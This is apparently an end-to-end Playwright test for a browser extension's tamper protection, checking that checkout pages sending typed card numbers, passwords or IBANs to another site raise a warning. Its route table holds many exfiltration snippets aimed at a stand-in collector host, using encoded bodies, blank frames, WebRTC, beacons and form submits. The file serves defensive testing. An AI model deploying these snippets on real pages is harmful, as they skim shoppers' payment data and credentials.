#!/usr/bin/env node
// ── tools/e2e-exfil-channels.mjs ─────────────────────────────────────────────────
// Real-Chromium test (5.2.1, design doc "Exfiltration channels" E1–E6) for the Tamper protection's outgoing-data check:
// on a closely watched checkout page (level 2, a /checkout address), a typed secret sent to another site by each route
// below must give the expected sign in the tamper warning window; the negative cases must give no window.
//   E1 binary (Uint8Array) and Blob bodies · E2 a WebRTC data channel (loop-back pair; the peer is named) ·
//   E3 fetch / sendBeacon taken from a NEW blank frame, and from window.open("") · E4 a card number posted to a Worker
//   (tgSecretToWorker, "Worker") · E5 hex, reversed and base64-of-digits copies; a password as hex; an IBAN reversed ·
//   E6 window.open, location.href = …, a script-submitted form to a new window.
//   Negative: the same binary body to the page's own site; a Worker message without a secret; a navigation to another
//   site without the value; a blank frame's fetch to the page's own site.
// Also: the tamper protection's registrations carry matchOriginAsFallback, and only they and Scam protection's do (6.1.0).
// Test hosts are mapped to a local server (--host-resolver-rules); levels, messages and rule ids come from the
// extension's own modules (C39a).
//
// Usage:  node e2e-exfil-channels.mjs --extension ../3P-Matrix [--chromium <path>]
// Exit:   0 = all pass · 1 = a case failed · 2 = did not run (C38)
// ─────────────────────────────────────────────────────────────────────────────

import { createServer } from "node:http";
import { existsSync } from "node:fs";
import { resolve, join } from "node:path";
import { pathToFileURL } from "node:url";

// ── Settings (one place) ─────────────────────────────────────────────────────
const EXIT = Object.freeze({ OK: 0, FAILED: 1, DID_NOT_RUN: 2 });
const LOCAL_ADDRESS = "127.0.0.1";
const HOST_A = "shop-a.test";                       // the page under test
const HOST_B = "collector-b.test";                  // "another site"
const SW_SETTLE_MS = 1500;                          // first rule/script apply after install
const APPLY_SETTLE_MS = 1500;                       // a level change re-registers scripts
const WINDOW_TIMEOUT_MS = 8000;                     // a warning window must open within this
const NO_WINDOW_WAIT_MS = 5000;                     // …and must NOT open within this (negative cases)
const ARM_SETTLE_MS = 800;                          // the arm message reaches the page's MAIN world
const POLL_MS = 200;
const CARD = "4111 1111 1111 1111";
const PASSWORD = "Tr0ub4dor&3x";
const IBAN = "NL91 ABNA 0417 1643 00";              // a valid (MOD-97) example IBAN
const TAMPER_SCRIPT = "security/tamper-guard-page.js";
const SECRET_FIELD = Object.freeze({ CARD: "card", PASSWORD: "password", IBAN: "iban" });

// The field each page shows (id "v"); the value typed into it.
const FIELDS = Object.freeze({
  [SECRET_FIELD.CARD]:     { html: `<input id="v" autocomplete="cc-number">`, value: CARD },
  [SECRET_FIELD.PASSWORD]: { html: `<input id="v" type="password" name="pw">`, value: PASSWORD },
  [SECRET_FIELD.IBAN]:     { html: `<input id="v" name="iban">`,               value: IBAN }
});

// Route → { field, rule key (data/tamper-rules.js TAMPER_RULE), send code (D = the destination origin, V = the value),
// expect: true = warns with that rule, false = no window, detail: text the window must show (optional) }.
// `own`: D is the page's own origin.
const ROUTES = Object.freeze({
  "E1 binary body":        { field: SECRET_FIELD.CARD, rule: "CARD_SENT", expect: true,
    code: `fetch(D + "/c", { method: "POST", mode: "no-cors", body: new TextEncoder().encode("n=" + V) }).catch(() => {});` },
  "E1 Blob body":          { field: SECRET_FIELD.CARD, rule: "CARD_SENT", expect: true,
    code: `fetch(D + "/c", { method: "POST", mode: "no-cors", body: new Blob(["n=" + V]) }).catch(() => {});` },
  "E2 WebRTC data channel": { field: SECRET_FIELD.CARD, rule: "CARD_SENT", expect: true, peer: true,
    code: `const a = new RTCPeerConnection(), b = new RTCPeerConnection();
           a.onicecandidate = (e) => e.candidate && b.addIceCandidate(e.candidate);
           b.onicecandidate = (e) => e.candidate && a.addIceCandidate(e.candidate);
           const ch = a.createDataChannel("x"); ch.onopen = () => ch.send("n=" + V);
           a.createOffer().then((o) => a.setLocalDescription(o)).then(() => b.setRemoteDescription(a.localDescription))
            .then(() => b.createAnswer()).then((o) => b.setLocalDescription(o)).then(() => a.setRemoteDescription(b.localDescription));` },
  "E3 fetch from a new blank frame": { field: SECRET_FIELD.CARD, rule: "CARD_SENT", expect: true,
    code: `const f = document.createElement("iframe"); document.body.appendChild(f);
           f.contentWindow.fetch(D + "/c", { method: "POST", mode: "no-cors", body: "n=" + V }).catch(() => {});` },
  "E3 sendBeacon from a new blank frame": { field: SECRET_FIELD.CARD, rule: "CARD_SENT", expect: true,
    code: `const f = document.createElement("iframe"); document.body.appendChild(f); f.contentWindow.navigator.sendBeacon(D + "/b", "n=" + V);` },
  "E3 fetch from window.open(\"\")": { field: SECRET_FIELD.CARD, rule: "CARD_SENT", expect: true,
    code: `const w = window.open("", "_blank", "popup,width=50,height=50");
           w.fetch(D + "/c", { method: "POST", mode: "no-cors", body: "n=" + V }).catch(() => {});` },
  "E4 card number posted to a Worker": { field: SECRET_FIELD.CARD, rule: "SECRET_TO_WORKER", expect: true, detail: "Worker",
    code: `const w = new Worker(URL.createObjectURL(new Blob(["onmessage = () => {}"]))); w.postMessage({ card: V });` },
  "E5 hex copy":            { field: SECRET_FIELD.CARD, rule: "CARD_SENT", expect: true,
    code: `fetch(D + "/c", { method: "POST", mode: "no-cors", body: [...V].map((c) => c.charCodeAt(0).toString(16)).join("") }).catch(() => {});` },
  "E5 reversed copy":       { field: SECRET_FIELD.CARD, rule: "CARD_SENT", expect: true,
    code: `fetch(D + "/c", { method: "POST", mode: "no-cors", body: [...V].reverse().join("") }).catch(() => {});` },
  "E5 base64 of the digits": { field: SECRET_FIELD.CARD, rule: "CARD_SENT", expect: true,
    code: `fetch(D + "/c", { method: "POST", mode: "no-cors", body: btoa(V.replace(/ /g, "")) }).catch(() => {});` },
  "E5 password as hex":     { field: SECRET_FIELD.PASSWORD, rule: "PASSWORD_SENT", expect: true,
    code: `fetch(D + "/p", { method: "POST", mode: "no-cors", body: [...V].map((c) => c.charCodeAt(0).toString(16)).join("") }).catch(() => {});` },
  "E5 IBAN reversed":       { field: SECRET_FIELD.IBAN, rule: "IBAN_SENT", expect: true,
    code: `fetch(D + "/i", { method: "POST", mode: "no-cors", body: [...V.replace(/ /g, "")].reverse().join("") }).catch(() => {});` },
  "E6 window.open":         { field: SECRET_FIELD.CARD, rule: "CARD_SENT", expect: true,
    code: `window.open(D + "/o?n=" + encodeURIComponent(V), "_blank", "popup,width=50,height=50");` },
  "E6 location.href =":     { field: SECRET_FIELD.CARD, rule: "CARD_SENT", expect: true,
    code: `location.href = D + "/o?n=" + encodeURIComponent(V);` },
  "E6 script-submitted form": { field: SECRET_FIELD.CARD, rule: "CARD_SENT", expect: true,
    code: `const f = document.createElement("form"); f.method = "POST"; f.action = D + "/f"; f.target = "_blank";
           const i = document.createElement("input"); i.name = "n"; i.value = V; f.append(i); document.body.append(f); f.submit();` },
  // ── negative ──
  "no: binary body to the page's own site": { field: SECRET_FIELD.CARD, expect: false, own: true,
    code: `fetch(D + "/c", { method: "POST", body: new TextEncoder().encode("n=" + V) }).catch(() => {});` },
  "no: Worker message without a secret": { field: SECRET_FIELD.CARD, expect: false,
    code: `const w = new Worker(URL.createObjectURL(new Blob(["onmessage = () => {}"]))); w.postMessage({ cart: 3 });` },
  "no: navigation to another site without the value": { field: SECRET_FIELD.CARD, expect: false,
    code: `location.href = D + "/thanks";` },
  "no: blank frame's fetch to the page's own site": { field: SECRET_FIELD.CARD, expect: false, own: true,
    code: `const f = document.createElement("iframe"); document.body.appendChild(f);
           f.contentWindow.fetch(D + "/c", { method: "POST", body: "n=" + V }).catch(() => {});` }
});

function arg(name) { const i = process.argv.indexOf(`--${name}`); return i === -1 ? null : process.argv[i + 1]; }
function didNotRun(msg) { console.error(`e2e-exfil-channels: DID NOT RUN — ${msg}`); process.exit(EXIT.DID_NOT_RUN); }
function sleep(ms) { return new Promise((r) => setTimeout(r, ms)); }

const ext = arg("extension");
if (!ext || !existsSync(join(ext, "manifest.json"))) didNotRun("missing or invalid --extension <folder>");
const EXT = resolve(ext);
let chromium, C, M, R;
try { ({ chromium } = await import("playwright")); } catch { didNotRun("the playwright package is not installed"); }
try {
  C = await import(pathToFileURL(join(EXT, "data/constants.js")).href);
  M = await import(pathToFileURL(join(EXT, "data/message-types.js")).href);
  R = await import(pathToFileURL(join(EXT, "data/tamper-rules.js")).href);
} catch (e) { didNotRun(`cannot import extension modules: ${e.message}`); }

const pathOf = (name) => "/checkout/" + encodeURIComponent(name);
function buildPages(port) {
  const pages = {};
  for (const [name, r] of Object.entries(ROUTES)) {
    const dest = `http://${r.own ? HOST_A : HOST_B}:${port}`;
    pages[pathOf(name)] = `<!doctype html><title>pay</title><form onsubmit="return false">${FIELDS[r.field].html}
      <button id="go">Pay</button></form><script>const D = ${JSON.stringify(dest)};
      document.getElementById("go").onclick = () => { const V = document.getElementById("v").value; ${r.code} };</script>`;
  }
  return pages;
}
let PAGES = {};
const server = createServer((req, res) => {
  const path = req.url.split(/[?#]/)[0];
  res.writeHead(200, { "content-type": "text/html" });
  res.end(PAGES[path] || "<!doctype html><title>other</title><p>other");
});
await new Promise((r) => server.listen(0, LOCAL_ADDRESS, r));
const PORT = server.address().port;
PAGES = buildPages(PORT);
const url = (host, path) => `http://${host}:${PORT}${path}`;

let ctx = null, failed = 0;
function ok(name, cond, info) {
  if (!cond) failed++;
  console.log(`${cond ? "PASS" : "FAIL"} ${name}${cond ? "" : "  " + JSON.stringify(info)}`);
}

try {
  ctx = await chromium.launchPersistentContext("", {
    headless: false, executablePath: arg("chromium") || undefined,
    args: ["--headless=new", `--disable-extensions-except=${EXT}`, `--load-extension=${EXT}`,
           `--host-resolver-rules=MAP ${HOST_A} ${LOCAL_ADDRESS}, MAP ${HOST_B} ${LOCAL_ADDRESS}`]
  });
  let [sw] = ctx.serviceWorkers();
  if (!sw) sw = await ctx.waitForEvent("serviceworker");
  const extId = new URL(sw.url()).host;
  await sleep(SW_SETTLE_MS);
  const ctl = await ctx.newPage(); await ctl.goto(`chrome-extension://${extId}/ui/protections.html`);
  const send = (msg) => ctl.evaluate((m) => chrome.runtime.sendMessage(m), msg);
  await send({ type: M.MSG_SET_STARTUP_LEVEL, level: C.LEVEL.MILD });
  await sleep(APPLY_SETTLE_MS);

  // ── E3: only the tamper protection's registrations reach blank frames ──
  const regs = await ctl.evaluate(() => chrome.scripting.getRegisteredContentScripts());
  const tamperRegs = regs.filter((r) => r.js.includes(TAMPER_SCRIPT));
  ok("E3: the tamper protection's registrations set matchOriginAsFallback", tamperRegs.length > 0 &&
     tamperRegs.every((r) => r.matchOriginAsFallback === true), tamperRegs);
  ok("E3: …and only they and Scam protection's do (6.1.0)", regs.filter((r) => r.matchOriginAsFallback === true).every((r) =>
     r.js.includes(TAMPER_SCRIPT) || r.js.includes("security/tamper-guard-bridge.js") ||
     r.js.includes("security/scam-guard-page.js") || r.js.includes("security/scam-guard-bridge.js")), regs.map((r) => [r.id, r.matchOriginAsFallback]));

  function isWarning(p) { return p.url().includes(C.TAMPER_WARNING_PAGE); }
  function nextWarning(timeout) {
    const known = new Set(ctx.pages());
    return (async () => {
      for (let waited = 0; waited < timeout; waited += POLL_MS) {
        const w = ctx.pages().find((p) => !known.has(p) && isWarning(p));
        if (w) {
          for (let t = 0; t < timeout; t += POLL_MS) {
            const title = await w.textContent("#tgTitle").catch(() => null);
            if (title && title !== "…") break;
            await sleep(POLL_MS);
          }
          return w;
        }
        await sleep(POLL_MS);
      }
      return null;
    })();
  }
  const signalsOf = (win) => win.textContent("#tgSignals");

  for (const [name, r] of Object.entries(ROUTES)) {
    const pg = await ctx.newPage();
    await pg.goto(url(HOST_A, pathOf(name)));
    await sleep(ARM_SETTLE_MS);
    await pg.fill("#v", FIELDS[r.field].value);
    const warnP = nextWarning(r.expect ? WINDOW_TIMEOUT_MS : NO_WINDOW_WAIT_MS);
    await pg.click("#go").catch(() => { /* the page may navigate away */ });
    const w = await warnP;
    const list = w ? await signalsOf(w).catch(() => "") : "";
    if (r.expect) {
      const label = R.TAMPER_RULE_BY_ID[R.TAMPER_RULE[r.rule]].label;
      const where = r.peer ? null : (r.detail || HOST_B);
      ok(`${name}: warns — "${label}"`, !!w && list.includes(label) && (!where || list.includes(where)), { list });
      if (r.peer) ok(`${name}: …naming the peer (its address or "${C.TAMPER_PEER_DEST_TOKEN}")`, !!w &&
         (list.includes(C.TAMPER_PEER_DEST_TOKEN) || /\d+\.\d+\.\d+\.\d+/.test(list)), { list });
    } else {
      ok(`${name}: no window`, !w, { list });
    }
    if (w) await w.click("#btnIgnore").catch(() => {});
    for (const p of ctx.pages()) if (p !== ctl) await p.close().catch(() => {});
  }
} catch (e) {
  failed++;
  console.error("e2e-exfil-channels: error —", e);
} finally {
  if (ctx) await ctx.close().catch(() => {});
  server.close();
}

if (failed) { console.error(`e2e-exfil-channels: FAIL — ${failed} case(s)`); process.exit(EXIT.FAILED); }
console.log("e2e-exfil-channels: ALL PASS");
process.exit(EXIT.OK);
